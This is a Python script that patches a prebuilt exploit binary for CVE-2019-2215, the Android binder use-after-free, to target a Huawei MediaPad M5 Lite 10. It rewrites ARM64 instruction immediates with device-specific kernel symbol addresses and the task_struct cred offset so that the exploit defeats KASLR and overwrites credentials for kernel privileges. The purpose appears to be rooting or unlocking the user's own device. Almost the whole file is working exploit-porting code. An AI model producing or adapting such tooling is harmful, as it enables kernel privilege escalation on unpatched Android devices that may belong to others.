#!/usr/bin/env python3
"""Patch the ANE race-proven CVE-2019-2215 binary for BAH2-W19 (MediaPad M5 Lite 10).

The pristine working binary (`unlock/backup/cve-2019-2215_working_0x134c838`)
does not store absolute kernel addresses as literals. The compiler folded them:

  6b14: movz  x8, #0x7bf8
  6b24: movk  x8, #0xf70b, lsl #16
  6b28: movk  x8, #0x7f,   lsl #32   -> x8 = -FAIR_SCHED_CLASS (0x0000007ff70b7bf8)
  6b2c: add   x1, x19, x8            -> kaslr = leaked_fair - FAIR
  6b34: movz  w22, #0xc838
  6b40: movk  w22, #0x134, lsl #16   -> w22 = AVC_CACHE - FAIR_SCHED_CLASS
  6b44: add   x1, x19, x22           -> @avc_cache = leaked_fair + delta
  6ac8: add   x0, x8, #0x618         -> task_struct.cred offset

Device-derived values (targets/m5lite10/kernel_image.raw via vmlinux-to-elf):
  fair_sched_class = 0xffffff8008da8408
  avc_cache        = 0xffffff8009fd8c40
  delta            = 0x1230838
  cred offset      = 0x610   (verified get_task_cred: ldr [task,#0x610])

Patching only immediates preserves layout and race timing. The result is
host-verified by re-disassembling the patched file.
"""
import struct

SRC = "unlock/backup/cve-2019-2215_working_0x134c838"
DST = "unlock/cve-2019-2215_bah2_w19"

FAIR = 0xFFFFFF8008DA8408
AVC = 0xFFFFFF8009FD8C40
DELTA = AVC - FAIR
NEG_FAIR = (-FAIR) & 0xFFFFFFFFFFFFFFFF

MOVZ = lambda rd, imm, hw: 0xD2800000 | (hw << 21) | ((imm & 0xFFFF) << 5) | rd
MOVK = lambda rd, imm, hw: 0xF2800000 | (hw << 21) | ((imm & 0xFFFF) << 5) | rd
MOVZ32 = lambda rd, imm, hw: 0x52800000 | (hw << 21) | ((imm & 0xFFFF) << 5) | rd
MOVK32 = lambda rd, imm, hw: 0x72800000 | (hw << 21) | ((imm & 0xFFFF) << 5) | rd


def put(d, off, word, expect):
    cur = struct.unpack_from("<I", d, off)[0]
    assert cur == expect, f"@{off:#x}: expected {expect:#010x}, found {cur:#010x}"
    struct.pack_into("<I", d, off, word)


def main():
    d = bytearray(open(SRC, "rb").read())

    assert (NEG_FAIR >> 48) == 0
    put(d, 0x6B14, MOVZ(8, NEG_FAIR & 0xFFFF, 0), 0xD28F7F08)
    put(d, 0x6B24, MOVK(8, (NEG_FAIR >> 16) & 0xFFFF, 1), 0xF2BEE168)
    put(d, 0x6B28, MOVK(8, (NEG_FAIR >> 32) & 0xFFFF, 2), 0xF2C00FE8)
    put(d, 0x6B34, MOVZ32(22, DELTA & 0xFFFF, 0), 0x52990716)
    put(d, 0x6B40, MOVK32(22, (DELTA >> 16) & 0xFFFF, 1), 0x72A02696)
    put(d, 0x6AC8, 0x91000000 | ((0x610 & 0xFFF) << 10) | (8 << 5), 0x91186100)

    open(DST, "wb").write(bytes(d))
    print(f"wrote {DST}: {len(d)} bytes")
    print(f"  -FAIR = {NEG_FAIR:#018x}")
    print(f"  delta = {DELTA:#x}")


if __name__ == "__main__":
    main()
